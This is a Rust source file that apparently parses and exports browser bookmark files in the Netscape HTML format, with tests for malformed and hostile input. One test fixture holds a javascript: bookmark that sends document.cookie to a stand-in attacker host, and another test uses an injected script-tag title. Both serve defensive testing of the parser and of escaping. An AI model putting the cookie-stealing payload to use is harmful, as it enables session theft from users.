//! Bookmarks as the file every browser gives and takes (DECISIONS Z29): the HTML list Netscape began with, which Chrome,
//! Firefox and Safari still write.
//!
//! What is taken in may be anything a site gave the person to download. It is read as text, once from its beginning to
//! its end, and never as a page: nothing in it runs or is fetched. Only addresses of the web are taken (`page_of`), so no
//! script waits under a name the person knows.

use super::kept::{Bookmark, DEEPEST, by_folder, page_of};

/// The largest file that is read, and the most lines taken from it.
pub const AT_MOST: usize = 32 * 1024 * 1024;

/// A line of the file: a page, a folder that begins, and its end.
#[derive(Clone, Debug, PartialEq)]
pub enum Line {
    Page { address: String, title: String, at: Option<i64> },
    Folder { title: String },
    End,
}

/// What is in a bookmark file, and how many of its lines are no pages of the web (a script, a search of a browser's own).
/// `None`: it is no such file.
pub fn read(text: &str) -> Option<(Vec<Line>, usize)> {
    let (mut out, mut left_out) = (Vec::new(), 0);
    // The lists that are open: whether each is a folder's.
    let mut open: Vec<bool> = Vec::new();
    let mut named: Option<String> = None;
    let (mut rest, mut lists) = (text, 0);
    while let Some(at) = rest.find('<') {
        rest = &rest[at..];
        if let Some(comment) = rest.strip_prefix("<!--") {
            rest = comment.find("-->").map_or("", |end| &comment[end + 3..]);
            continue;
        }
        let Some(end) = end_of_tag(rest) else { break };
        let (tag, after) = (&rest[1..end], &rest[end + 1..]);
        rest = after;
        let name = tag.split(|c: char| c.is_whitespace() || c == '>').next().unwrap_or_default().to_ascii_lowercase();
        let words = || unescaped(&after[..after.find('<').unwrap_or(after.len())]);
        match name.as_str() {
            "h3" => {
                empty(&mut named, &mut out);
                named = Some(words());
            }
            "dl" => {
                lists += 1;
                let deep = open.iter().filter(|f| **f).count();
                // Deeper than folders go here: what is in it stays in the one around it.
                let title = named.take().filter(|_| deep + 2 < DEEPEST);
                open.push(title.is_some());
                out.extend(title.map(|title| Line::Folder { title }));
            }
            "/dl" => {
                empty(&mut named, &mut out);
                if open.pop() == Some(true) {
                    out.push(Line::End);
                }
            }
            "a" => {
                empty(&mut named, &mut out);
                let address = attribute(tag, "href").unwrap_or_default();
                if page_of(&address).is_none() {
                    left_out += 1;
                    continue;
                }
                let at = attribute(tag, "add_date").and_then(|d| d.trim().parse::<i64>().ok()).and_then(|s| s.checked_mul(1000)).filter(|at| *at > 0 && *at <= crate::now_ms());
                out.push(Line::Page { address, title: words(), at });
            }
            _ => {}
        }
    }
    empty(&mut named, &mut out);
    (lists > 0 || !out.is_empty()).then_some((out, left_out))
}

/// A folder that was named and has no list after its name: there is nothing in it.
fn empty(named: &mut Option<String>, out: &mut Vec<Line>) {
    if let Some(title) = named.take() {
        out.extend([Line::Folder { title }, Line::End]);
    }
}

/// Where a tag that begins here ends: its `>`, not one that is in the quotes of an attribute.
fn end_of_tag(text: &str) -> Option<usize> {
    let mut quote = None;
    for (at, b) in text.bytes().enumerate().skip(1) {
        match (quote, b) {
            (None, b'>') => return Some(at),
            (None, b'"' | b'\'') => quote = Some(b),
            (Some(q), _) if q == b => quote = None,
            _ => {}
        }
    }
    None
}

/// What an attribute of a tag says.
fn attribute(tag: &str, wanted: &str) -> Option<String> {
    let mut rest = tag.split_once(char::is_whitespace)?.1;
    loop {
        rest = rest.trim_start_matches(|c: char| c.is_whitespace() || c == '/');
        let end = rest.find(|c: char| c.is_whitespace() || c == '=').unwrap_or(rest.len());
        let (name, after) = rest.split_at(end);
        if name.is_empty() && after.is_empty() {
            return None;
        }
        let Some(value) = after.trim_start().strip_prefix('=') else {
            rest = after;
            continue;
        };
        let value = value.trim_start();
        let (said, after) = match value.chars().next().filter(|c| matches!(c, '"' | '\'')) {
            Some(quote) => value[1..].split_once(quote).unwrap_or((&value[1..], "")),
            None => value.split_at(value.find(char::is_whitespace).unwrap_or(value.len())),
        };
        if name.eq_ignore_ascii_case(wanted) {
            return Some(unescaped(said).trim().to_string());
        }
        rest = after;
    }
}

/// Text as it reads: `&amp;` is `&`.
fn unescaped(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(at) = rest.find('&') {
        out.push_str(&rest[..at]);
        rest = &rest[at..];
        // The longest one there is to know is `&#1114111;`.
        let end = rest.bytes().take(12).position(|b| b == b';');
        let sign = end.and_then(|end| match &rest[1..end] {
            "amp" => Some('&'),
            "lt" => Some('<'),
            "gt" => Some('>'),
            "quot" => Some('"'),
            "apos" => Some('\''),
            "nbsp" => Some(' '),
            n => {
                let n = n.strip_prefix('#')?;
                char::from_u32(match n.strip_prefix(['x', 'X']) {
                    Some(hex) => u32::from_str_radix(hex, 16).ok()?,
                    None => n.parse().ok()?,
                })
            }
        });
        match (sign, end) {
            (Some(c), Some(end)) => {
                out.push(c);
                rest = &rest[end + 1..];
            }
            _ => {
                out.push('&');
                rest = &rest[1..];
            }
        }
    }
    out.push_str(rest);
    out
}

fn escaped(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            c => out.push(c),
        }
    }
    out
}

/// Every bookmark, as the file other browsers take in.
pub fn write(all: &[Bookmark]) -> String {
    let mut out = String::from("<!DOCTYPE NETSCAPE-Bookmark-file-1>\n<META HTTP-EQUIV=\"Content-Type\" CONTENT=\"text/html; charset=UTF-8\">\n<TITLE>Bookmarks</TITLE>\n<H1>Bookmarks</H1>\n<DL><p>\n");
    let of = by_folder(all);
    // The folders that are open, each with what of it is still to be written.
    let mut open = vec![of.get(&None).map(Vec::as_slice).unwrap_or_default().iter()];
    while let Some(now) = open.last_mut() {
        let Some(b) = now.next() else {
            open.pop();
            out.push_str(&format!("{}</DL><p>\n", "    ".repeat(open.len())));
            continue;
        };
        let (space, at) = ("    ".repeat(open.len()), b.at / 1000);
        match &b.address {
            Some(address) => out.push_str(&format!("{space}<DT><A HREF=\"{}\" ADD_DATE=\"{at}\">{}</A>\n", escaped(address), escaped(&b.title))),
            None => {
                out.push_str(&format!("{space}<DT><H3 ADD_DATE=\"{at}\">{}</H3>\n{space}<DL><p>\n", escaped(&b.title)));
                open.push(of.get(&Some(b.id.as_str())).map(Vec::as_slice).unwrap_or_default().iter());
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;

    use super::super::kept::{Kept, NewBookmark};
    use super::*;
    use crate::db::Db;
    use crate::events::EventLog;

    fn page(address: &str, title: &str) -> Line {
        Line::Page { address: address.into(), title: title.into(), at: None }
    }

    #[test]
    fn a_file_of_another_browser_is_read_with_its_folders() {
        let file = r#"<!DOCTYPE NETSCAPE-Bookmark-file-1>
<!-- <DT><A HREF="https://hidden.example/">In a comment</A> -->
<TITLE>Bookmarks</TITLE><H1>Bookmarks</H1>
<DL><p>
    <DT><H3 ADD_DATE="1700000000" PERSONAL_TOOLBAR_FOLDER="true">Birds &amp; more</H3>
    <DL><p>
        <DT><A HREF="https://example.org/?a=1&amp;b=2" ADD_DATE="1700000000" ICON="data:image/png;base64,AA>A">Herons &#x2014; &quot;grey&quot;</A>
        <DT><H3>Nothing in it</H3>
    </DL><p>
    <dt><a href='http://example.org/b'>Second</a>
    <DT><A HREF="javascript:fetch('https://evil.example/'+document.cookie)">My bank</A>
    <DT><A HREF="place:sort=8">Most visited</A>
</DL><p>"#;
        let (lines, left_out) = read(file).unwrap();
        assert_eq!(
            lines,
            [
                Line::Folder { title: "Birds & more".into() },
                Line::Page { address: "https://example.org/?a=1&b=2".into(), title: "Herons — \"grey\"".into(), at: Some(1_700_000_000_000) },
                Line::Folder { title: "Nothing in it".into() },
                Line::End,
                Line::End,
                page("http://example.org/b", "Second"),
            ]
        );
        assert_eq!(left_out, 2, "a script and a browser's own search are no pages");
        assert!(read("Dear Ada,\nno list is in this letter. 3 < 5 & 7 > 2").is_none());
    }

    #[test]
    fn a_file_made_to_do_harm_is_read_to_its_end_and_does_none() {
        // Folders without end, quotes that never close, a tag that never ends, signs that are none.
        let deep = "<DT><H3>x</H3><DL><p>".repeat(20_000) + "<DT><A HREF=\"https://example.org/\">in</A>";
        let (lines, _) = read(&deep).unwrap();
        assert_eq!(lines.iter().filter(|l| matches!(l, Line::Folder { .. })).count(), DEEPEST - 2);
        assert_eq!(lines.last(), Some(&page("https://example.org/", "in")));
        assert!(read(&"<a href=\"".repeat(200_000)).is_none());
        assert_eq!(read("<DL><a href=https://example.org/ title>&#xFFFFFFFF;&#0;&é;&amp</a>").unwrap().0, [page("https://example.org/", "&#xFFFFFFFF;\0&é;&amp")]);
    }

    #[test]
    fn what_is_written_is_read_again_the_same() {
        let db = Arc::new(Db::memory().unwrap());
        let kept = Kept::new(db.clone(), Arc::new(EventLog::new(db)));
        let add = |address: Option<&str>, title: &str, folder: Option<&str>| {
            kept.add(&NewBookmark { address: address.map(str::to_string), title: title.into(), folder: folder.map(str::to_string) }).unwrap().id
        };
        let birds = add(None, "Birds <b>\"&'", None);
        add(Some("https://example.org/?a=1&b=%22"), "</A><script>alert(1)</script>", Some(&birds));
        let inner = add(None, "Inner", Some(&birds));
        add(Some("https://example.org/in"), "In", Some(&inner));
        add(Some("https://example.org/top"), "Top", None);
        let file = write(&kept.bookmarks().unwrap());
        assert!(!file.contains("<script>") && !file.contains("<b>"), "{file}");
        let (lines, left_out) = read(&file).unwrap();
        assert_eq!(left_out, 0);
        let named: Vec<&str> = lines
            .iter()
            .map(|l| match l {
                Line::Page { title, .. } | Line::Folder { title } => title.as_str(),
                Line::End => ".",
            })
            .collect();
        assert_eq!(named, ["Birds <b>\"&'", "</A><script>alert(1)</script>", "Inner", "In", ".", ".", "Top"]);
        // Brought in: in a folder of their own, beside what is there.
        assert_eq!(kept.bring_in("From a file", &lines).unwrap(), (3, 2));
        let all = kept.bookmarks().unwrap();
        let from = all.iter().find(|b| b.title == "From a file").unwrap();
        assert_eq!(all.iter().filter(|b| b.folder.as_deref() == Some(&from.id)).map(|b| b.title.as_str()).collect::<Vec<_>>(), ["Birds <b>\"&'", "Top"]);
    }
}
